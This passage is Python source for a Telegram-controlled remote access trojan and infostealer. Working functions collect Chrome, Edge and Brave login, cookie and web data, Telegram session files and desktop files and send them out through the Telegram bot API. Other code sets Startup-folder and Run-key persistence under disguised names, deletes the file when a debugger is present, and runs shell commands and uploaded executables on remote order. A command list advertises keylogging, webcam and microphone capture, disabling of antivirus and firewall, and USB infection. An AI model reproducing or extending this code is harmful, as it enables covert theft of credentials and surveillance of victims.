/play_sound <type> - Play system sounds (beep, alarm, error)

🦠 INFECTION & PERSISTENCE:
/usb_infect - Create autorun.inf on connected USB drives

📁 FILE OPERATIONS:
/upload_execute - Upload and auto-execute files (.exe, .bat, .ps1)
/execute_command - Alias for /system_command
/get_file "PATH" - Get File by its Full Path
/file_monitor - Monitor file system changes for 60 seconds

⚠️ IMPORTANT:
• All commands work in REAL-TIME
• Some commands require admin privileges
• Some commands require additional modules (pip install module_name)
• Use responsibly and legally
• Test on your own systems only

📞 Support: Use /help for basic commands
"""
    
    await update.message.reply_text(help_text)

# ====================== ALIASES FOR EXISTING COMMANDS ======================== #

# Map new commands to existing ones for compatibility
async def command_execute_command(update, context: CallbackContext):
    """Alias for system_command"""
    await command_system_command(update, context)

async def command_open(update, context: CallbackContext):
    """Alias for open_website"""
    await command_open_website(update, context)

async def command_run(update, context: CallbackContext):
    """Alias for run_program"""
    await command_run_program(update, context)

# ====================== EXISTING FUNCTIONS (UNCHANGED) ======================== #

def Send_Desktop_Files():
    Desktop_Path = os.path.join(os.path.expanduser('~'), 'Desktop')
    Send_File_To_Telegram(Desktop_Path)

def Send_Telegram_Data():
    if not os.path.exists(os.path.join(os.getenv('APPDATA'), 'Telegram Desktop', 'tdata')):
        return
    
    zip_buffer = io.BytesIO()
    file_count = 0
    
    with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zipf:
        for item in os.listdir(os.path.join(os.getenv('APPDATA'), 'Telegram Desktop', 'tdata')):
            file_path = os.path.join(os.path.join(os.getenv('APPDATA'), 'Telegram Desktop', 'tdata'), item)
            if os.path.isfile(file_path):
                try:
                    if os.path.getsize(file_path) > 0:
                        zipf.write(file_path, item) 
                        file_count += 1
                except:
                    continue
    
    if file_count == 0:
        return
    
    zip_buffer.seek(0)
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    files = {'document': ('Telegram Files.zip', zip_buffer, 'application/zip')}
    data = {'chat_id': CHAT_ID}
    requests.post(url, files=files, data=data)

def send_all_browsers_data():
    browsers = [
        ("Chrome", os.path.join(os.getenv('LOCALAPPDATA'), 'Google', 'Chrome', 'User Data')),
        ("Edge", os.path.join(os.getenv('LOCALAPPDATA'), 'Microsoft', 'Edge', 'User Data')),
        ("Brave", os.path.join(os.getenv('LOCALAPPDATA'), 'BraveSoftware', 'Brave-Browser', 'User Data')),
    ]
    
    os.system("taskkill /f /im chrome.exe")
    os.system("taskkill /f /im msedge.exe")
    os.system("taskkill /f /im brave.exe")
    time.sleep(5)
    
    zip_buffer = io.BytesIO()
    
    with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zipf:
        for browser_name, browser_path in browsers:
            if os.path.exists(browser_path):
                target_files = [
                    "Local State",
                    "Default\\Web Data",
                    "Default\\Network\\Cookies",
                    "Default\\Login Data"
                ]
                for file_name in target_files:
                    file_path = os.path.join(browser_path, file_name)
                    if os.path.exists(file_path):
                        zip_name = f"{browser_name}/{file_name}"
                        zipf.write(file_path, zip_name)
    
    zip_buffer.seek(0)
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    files = {'document': ('All_Browsers_Data.zip', zip_buffer, 'application/zip')}
    data = {'chat_id': CHAT_ID}
    try:
        requests.post(url, files=files, data=data)
    except:
        pass

def add_persistence():
    startup = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
    exe_path = os.path.join(startup, 'systemhost.exe')
    
    import sys
    if hasattr(sys, '_MEIPASS'):
        with open(sys.executable, 'rb') as src:
            with open(exe_path, 'wb') as dst:
                dst.write(src.read())
    else:
        import shutil
        shutil.copy(sys.argv[0], exe_path)
    
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, 
                         r"Software\Microsoft\Windows\CurrentVersion\Run", 
                         0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, "SystemUpdate", 0, winreg.REG_SZ, exe_path)
    winreg.CloseKey(key)

def anti_debug():
    is_debugger = ctypes.windll.kernel32.IsDebuggerPresent()
    if is_debugger:
        import os
        os.remove(__file__)
        return True
    return False

async def command_chrome_all(update, context: CallbackContext):
    """Upload all Chrome data files"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    await update.message.reply_text("📦 Collecting all Chrome data...")
    
    chrome_path = os.path.join(os.getenv('LOCALAPPDATA'), 'Google', 'Chrome', 'User Data', 'Default')
    
    if not os.path.exists(chrome_path):
        await update.message.reply_text("❌ Chrome not found")
        return
    
    # List of Chrome files to upload
    chrome_files = [
        "Local State",
        "Login Data", 
        "Web Data",
        "Network\\Cookies",
        "History",
        "Bookmarks",
        "Preferences",
        "Shortcuts",
        "Top Sites",
        "Favicons"
    ]
    
    uploaded_count = 0
    
    for file_name in chrome_files:
        file_path = os.path.join(chrome_path, file_name)
        
        if os.path.exists(file_path):
            try:
                file_size = os.path.getsize(file_path)
                
                # Skip if too large
                if file_size > 20 * 1024 * 1024:  # 20MB limit
                    continue
                
                with open(file_path, 'rb') as f:
                    await update.message.reply_document(
                        document=f,
                        filename=f"{file_name.replace('\\', '_')}"
                    )
                uploaded_count += 1
                time.sleep(1)  # Avoid rate limits
                
            except Exception as e:
                pass
    
    if uploaded_count > 0:
        await update.message.reply_text(f"✅ Uploaded {uploaded_count} Chrome files")
    else:
        await update.message.reply_text("❌ No Chrome files found")


async def command_get_file(update, context: CallbackContext):
    """Download any file by its full path"""
    if str(update.message.chat_id) != CHAT_ID:
        await update.message.reply_text("❌ Unauthorized")
        return
    
    if context.args:
        # Join all arguments to handle paths with spaces
        file_path = " ".join(context.args).strip('"\'')  # Remove quotes if present
        
        # Check if file exists
        if os.path.exists(file_path):
            try:
                file_size = os.path.getsize(file_path)
                filename = os.path.basename(file_path)
                
                # Telegram file size limit (50MB)
                if file_size > 50 * 1024 * 1024:
                    await update.message.reply_text(f"❌ File too large: {file_size//1024//1024}MB (max 50MB)")
                    return
                
                await update.message.reply_text(f"📥 Downloading: {filename} ({file_size//1024}KB)")
                
                # Send the file
                with open(file_path, 'rb') as f:
                    await update.message.reply_document(
                        document=f,
                        filename=filename
                    )
                
                await update.message.reply_text(f"✅ File sent: {filename}")
                
            except PermissionError:
                await update.message.reply_text("❌ Permission denied to access file")
            except Exception as e:
                await update.message.reply_text(f"❌ Error: {str(e)}")
        else:
            await update.message.reply_text(f"❌ File not found: {file_path}")
    else:
        await update.message.reply_text("Usage: /get_file \"C:\\path\\to\\file.txt\"")


async def command_stuck_mouse(update, context: CallbackContext):
    """Temporarily disable mouse movement"""
    if str(update.message.chat_id) != CHAT_ID:
        await update.message.reply_text("❌ Unauthorized")
        return
    
    await update.message.reply_text("🖱️ Mouse stuck for 30 seconds...")
    
    # Block mouse movement by setting position repeatedly
    import threading
    
    def block_mouse():
        original_pos = pyautogui.position()
        start_time = time.time()
        
        while time.time() - start_time < 30:  # Block for 30 seconds
            # Move mouse back to original position
            pyautogui.moveTo(original_pos[0], original_pos[1])
            time.sleep(0.00)  # Very frequent updates
    
    threading.Thread(target=block_mouse, daemon=True).start()
    
    await update.message.reply_text("✅ Mouse will be stuck for 30 seconds")

# ====================== BASIC COMMANDS FOR COMPATIBILITY ======================== #

async def execute_command(update, context: CallbackContext):
    """Basic command execution"""
    user_id = str(update.message.chat_id)
    if user_id != CHAT_ID:
        await update.message.reply_text("❌ Unauthorized")
        return
    
    command = update.message.text.strip()
    
    if user_id not in user_dirs:
        user_dirs[user_id] = os.getcwd()
    
    try:
        os.chdir(user_dirs[user_id])
        result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=10)
        output = result.stdout if result.stdout else "✅ Command executed" if result.returncode == 0 else f"❌ Error:\n{result.stderr}"
        
        if len(output) > 4000:
            output = output[:4000] + "\n... (truncated)"
        
        await update.message.reply_text(f"```\n{output}\n```", parse_mode='Markdown')
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def start_bot(update, context: CallbackContext):
    """Start command"""
    user_id = str(update.message.chat_id)
    if user_id == CHAT_ID:
        welcome = """🤖 DR - X - L O L BOT ACTIVATED

✅ Use /advancedhelp for detailed command reference (50+ commands!)
✅ Use /help for basic commands
✅ Bot is running and connected

⚠️ Commands require proper authorization
🔒 Connection encrypted

Type /advancedhelp to see all available commands"""
        await update.message.reply_text(welcome)
    else:
        await update.message.reply_text("❌ Unauthorized")

async def command_help(update, context: CallbackContext):
    """Basic help"""
    basic_help = """🤖 BASIC COMMANDS:

🔧 System:
/system_info_full - Detailed system info
/list_processes - List running processes
/kill_process <name> - Kill process

📁 Files:
/download_sensitive - Find sensitive files
/upload_execute - Upload and execute files

🎥 Surveillance:
/screenshot_continuous <count> - Multiple screenshots
/webcam_video - Record video
/microphone_record - Record audio

🌐 Network:
/network_discover - Find network devices
/port_scan <ip> - Scan ports

🖱️ Control:
/remote_mouse <command> - Control mouse
/remote_keyboard <command> - Control keyboard

⚡ Advanced:
/advancedhelp - Show ALL 50+ commands with details
/avkill - Kill antivirus
/firewalloff - Disable firewall
/defenderoff - Disable Windows Defender
"""
    await update.message.reply_text(basic_help)

# ====================== START BOT ======================== #

def setup_telegram_terminal():
    application = Application.builder().token(BOT_TOKEN).build()
    
    # BASIC COMMANDS
    application.add_handler(CommandHandler("start", start_bot))
    application.add_handler(CommandHandler("help", command_help))
    application.add_handler(CommandHandler("advancedhelp", command_advancedhelp))
    # Add this with your other command handlers
    application.add_handler(CommandHandler("telegram_data", command_telegram_data))
    # ORIGINAL POWERFUL COMMANDS
    application.add_handler(CommandHandler("stealth", command_stealth))
    application.add_handler(CommandHandler("avkill", command_avkill))
    application.add_handler(CommandHandler("firewalloff", command_firewalloff))
    application.add_handler(CommandHandler("defenderoff", command_defenderoff))
    application.add_handler(CommandHandler("persistence_full", command_persistence_full))
    application.add_handler(CommandHandler("chrome_all", command_chrome_all))
    application.add_handler(CommandHandler("screenshot_continuous", command_screenshot_continuous, has_args=True))
    application.add_handler(CommandHandler("webcam_video", command_webcam_video))
    application.add_handler(CommandHandler("microphone_record", command_microphone_record))
    application.add_handler(CommandHandler("keylogger_advanced", command_keylogger_advanced))
    application.add_handler(CommandHandler("clipboard_advanced", command_clipboard_advanced))
    application.add_handler(CommandHandler("get_file", command_get_file, has_args=True))
    application.add_handler(CommandHandler("browser_creds", command_browser_creds))
    application.add_handler(CommandHandler("wifi_all", command_wifi_all))
    application.add_handler(CommandHandler("system_creds", command_system_creds))
    application.add_handler(CommandHandler("discord_full", command_discord_full))
    application.add_handler(CommandHandler("download_sensitive", command_download_sensitive))
    application.add_handler(CommandHandler("stuck_mouse", command_stuck_mouse))
    application.add_handler(CommandHandler("network_discover", command_network_discover))
    application.add_handler(CommandHandler("port_scan", command_port_scan, has_args=True))
    application.add_handler(CommandHandler("file_search_deep", command_file_search_deep, has_args=True))
    application.add_handler(CommandHandler("system_command", command_system_command, has_args=True))
    application.add_handler(CommandHandler("powershell", command_powershell, has_args=True))
    
    # NEWLY ADDED COMMANDS
    application.add_handler(CommandHandler("crypto_wallets", command_crypto_wallets))
    application.add_handler(CommandHandler("remote_desktop", command_remote_desktop))
    application.add_handler(CommandHandler("reset_bios", command_reset_bios))
    application.add_handler(CommandHandler("usb_infect", command_usb_infect))
    application.add_handler(CommandHandler("email_harvest", command_email_harvest))
    application.add_handler(CommandHandler("social_sessions", command_social_sessions))
    application.add_handler(CommandHandler("vpn_credentials", command_vpn_credentials))
    application.add_handler(CommandHandler("game_credentials", command_game_credentials))
    application.add_handler(CommandHandler("password_managers", command_password_managers))
    application.add_handler(CommandHandler("scan_documents", command_scan_documents, has_args=True))
    application.add_handler(CommandHandler("webcam_stream", command_webcam_stream))
    application.add_handler(CommandHandler("mic_live", command_mic_live))
    application.add_handler(CommandHandler("keystroke_analysis", command_keystroke_analysis))
    application.add_handler(CommandHandler("website_passwords", command_website_passwords))
    application.add_handler(CommandHandler("session_cookies", command_session_cookies))
    application.add_handler(CommandHandler("network_capture", command_network_capture))
    application.add_handler(CommandHandler("file_monitor", command_file_monitor))
    application.add_handler(CommandHandler("block_input", command_block_input))
    application.add_handler(CommandHandler("unblock_input", command_unblock_input))
    application.add_handler(CommandHandler("play_sound", command_play_sound, has_args=True))
    
    # REMOTE CONTROL COMMANDS
    application.add_handler(CommandHandler("remote_mouse", command_remote_mouse, has_args=True))
    application.add_handler(CommandHandler("remote_keyboard", command_remote_keyboard, has_args=True))
    application.add_handler(CommandHandler("open_website", command_open_website, has_args=True))
    application.add_handler(CommandHandler("run_program", command_run_program, has_args=True))
    
    # SYSTEM CONTROL COMMANDS
    application.add_handler(CommandHandler("system_shutdown", command_system_shutdown))
    application.add_handler(CommandHandler("system_restart", command_system_restart))
    application.add_handler(CommandHandler("system_lock", command_system_lock))
    application.add_handler(CommandHandler("system_logoff", command_system_logoff))
    application.add_handler(CommandHandler("kill_process", command_kill_process, has_args=True))
    application.add_handler(CommandHandler("list_processes", command_list_processes))
    application.add_handler(CommandHandler("system_info_full", command_system_info_full))
    
    # ALIASES
    application.add_handler(CommandHandler("execute", command_execute_command, has_args=True))
    application.add_handler(CommandHandler("open", command_open, has_args=True))
    application.add_handler(CommandHandler("run", command_run, has_args=True))
    application.add_handler(CommandHandler("sound", command_play_sound, has_args=True))
    
    # UPLOAD HANDLER
    application.add_handler(MessageHandler(filters.Document.ALL, command_upload_execute))
    
    # TEXT COMMAND HANDLER
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, execute_command))
    
    application.run_polling()

if __name__ == '__main__':
    # Start bot in background thread
    bot_thread = threading.Thread(target=setup_telegram_terminal, daemon=True)
    bot_thread.start()
    
    # Keep main thread alive
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\nBot stopped by user")
